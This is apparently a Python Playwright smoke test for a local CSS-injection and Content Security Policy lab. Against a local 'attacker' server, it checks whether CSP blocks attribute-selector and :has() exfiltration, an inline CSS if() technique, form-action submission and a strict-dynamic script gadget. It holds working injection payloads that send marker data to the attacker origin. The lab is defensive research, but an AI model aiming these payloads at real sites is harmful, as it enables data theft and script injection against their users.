#!/usr/bin/env python3
"""Check CSS selection, CSP resource gates, form action, and a nonce-script gadget."""

from __future__ import annotations

import sys
from http.client import HTTPConnection
from pathlib import Path
from urllib.parse import urlencode

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "labs"))
from css_csp_lab import start_servers  # noqa: E402


def check_host_gate(port: int) -> None:
    connection = HTTPConnection("127.0.0.1", port, timeout=3)
    try:
        connection.request("GET", "/", headers={"Host": "outside.invalid"})
        if connection.getresponse().status != 421:
            raise AssertionError("Lab accepted a foreign Host header")
    finally:
        connection.close()


def main() -> int:
    try:
        from playwright.sync_api import sync_playwright
    except ImportError:
        print("Install Playwright to run this browser smoke test", file=sys.stderr)
        return 2

    target, attacker = start_servers()
    target_origin = f"http://127.0.0.1:{target.server_port}"
    attacker_origin = f"http://127.0.0.1:{attacker.server_port}"

    def url(mode: str, **fields: str) -> str:
        return target_origin + "/?" + urlencode({"mode": mode, **fields})

    try:
        check_host_gate(target.server_port)
        check_host_gate(attacker.server_port)
        with sync_playwright() as playwright:
            browser = playwright.chromium.launch(executable_path="/usr/bin/chromium", headless=True)
            try:
                page = browser.new_page()
                css = (f'#probe[data-csh="CSH_BLUE"]' +
                       f'{{background-image:url("{attacker_origin}/mark?case=match")}}')
                with page.expect_response(lambda response: "/mark?case=match" in response.url):
                    page.goto(url("allow", css=css))
                if attacker.markers != [{"case": ["match"]}]:
                    raise AssertionError("Matching selector did not send the own marker")

                has_css = (f'main:has(input[name="CSH_BLUE"])' +
                           f'{{background-image:url("{attacker_origin}/mark?case=has")}}')
                with page.expect_response(lambda response: "/mark?case=has" in response.url):
                    page.goto(url("allow", css=has_css))
                if attacker.markers[-1] != {"case": ["has"]}:
                    raise AssertionError(":has() did not move the request to a visible ancestor")
                page.goto(url("allow", css=has_css.replace("CSH_BLUE", "CSH_RED")),
                          wait_until="networkidle")
                if len(attacker.markers) != 2:
                    raise AssertionError("Nonmatching :has() selector sent a request")

                for mode, rule in (
                    ("allow", css.replace("CSH_BLUE", "CSH_RED")),
                    ("style_block", css),
                    ("image_block", css),
                    ("multi_block", css),
                ):
                    page.goto(url(mode, css=rule), wait_until="networkidle")
                    if len(attacker.markers) != 2:
                        raise AssertionError(f"Unexpected CSS request in {mode}")
                    computed = page.evaluate(
                        "getComputedStyle(document.querySelector('#probe')).backgroundImage")
                    if (computed == "none") != (mode in ("allow", "style_block")):
                        raise AssertionError(f"Unexpected computed style in {mode}: {computed}")

                with page.expect_response(lambda response: "/mark?case=report" in response.url):
                    page.goto(url("report_only", css=css.replace("case=match", "case=report")))
                if attacker.markers[-1] != {"case": ["report"]}:
                    raise AssertionError("Report-only policy unexpectedly blocked the request")

                inline = f'background-image:url("{attacker_origin}/mark?case=attribute")'
                with page.expect_response(lambda response: "/mark?case=attribute" in response.url):
                    page.goto(url("attr_allow", style=inline))
                count = len(attacker.markers)
                page.goto(url("attr_block", style=inline), wait_until="networkidle")
                if len(attacker.markers) != count:
                    raise AssertionError("Blocked style attribute sent a request")
                if page.evaluate("getComputedStyle(document.querySelector('#probe')).backgroundImage") != "none":
                    raise AssertionError("Blocked style attribute still affected computed style")

                # Research observation, not a frozen pass condition. The 2025
                # inline-style technique can be stopped by attr()-taint rules.
                inline_if = ("--val:attr(data-csh);"
                             f'--pick:if(style(--val:"CSH_BLUE"): "{attacker_origin}/mark?case=inline-if";'
                             f' else: "{attacker_origin}/mark?case=wrong-branch");'
                             "background:image-set(var(--pick))")
                page.goto(url("attr_allow", style=inline_if))
                page.wait_for_timeout(150)
                inline_result = page.evaluate("""() => ({
                    chosen: getComputedStyle(document.querySelector('#probe')).getPropertyValue('--pick'),
                    background: getComputedStyle(document.querySelector('#probe')).backgroundImage
                })""")
                print("Inline CSS conditional observation:", inline_result,
                      "new requests:", attacker.markers[count:])

                form = (f'<form id=send action="{attacker_origin}/submit" method=get>'
                        '<input name=proof value=CSH_OWN><button>Submit own marker</button></form>')
                page.goto(url("form_open", html=form))
                with page.expect_response(lambda response: "/submit?proof=CSH_OWN" in response.url):
                    page.locator("#send button").click(no_wait_after=True)
                page.wait_for_url(attacker_origin + "/submit?proof=CSH_OWN")
                if attacker.submissions != [{"proof": ["CSH_OWN"]}]:
                    raise AssertionError("Missing form-action did not permit own-marker submission")
                page.goto(url("form_block", html=form))
                page.locator("#send button").click(no_wait_after=True)
                page.wait_for_timeout(150)
                if len(attacker.submissions) != 1 or not page.url.startswith(target_origin):
                    raise AssertionError("form-action 'none' failed to block submission")

                gadget = f'<input id=ConfigUrl- value="{attacker_origin}/gadget.js">'
                with page.expect_response(lambda response: response.url == attacker_origin + "/gadget.js"):
                    page.goto(url("gadget_allow", html=gadget))
                if page.evaluate("window.__cshGadgetProof") != "CSH_LAB_SCRIPT":
                    raise AssertionError("Trusted dynamic script did not load the lab gadget")
                page.goto(url("gadget_block", html=gadget))
                page.wait_for_timeout(150)
                if attacker.gadget_requests != 1 or page.evaluate("window.__cshGadgetProof") is not None:
                    raise AssertionError("Gadget ran without strict-dynamic")
                page.goto(url("gadget_allow"))
                if attacker.gadget_requests != 1:
                    raise AssertionError("Gadget loaded without attacker-controlled matching DOM")
            finally:
                browser.close()
        print("CSS/CSP smoke test: selectors/:has, policy gates, form-action, and trusted-script gadget pass")
        return 0
    except Exception as error:
        print(f"CSS/CSP smoke test failed: {error}", file=sys.stderr)
        return 1
    finally:
        target.shutdown()
        attacker.shutdown()
        target.server_close()
        attacker.server_close()


if __name__ == "__main__":
    raise SystemExit(main())
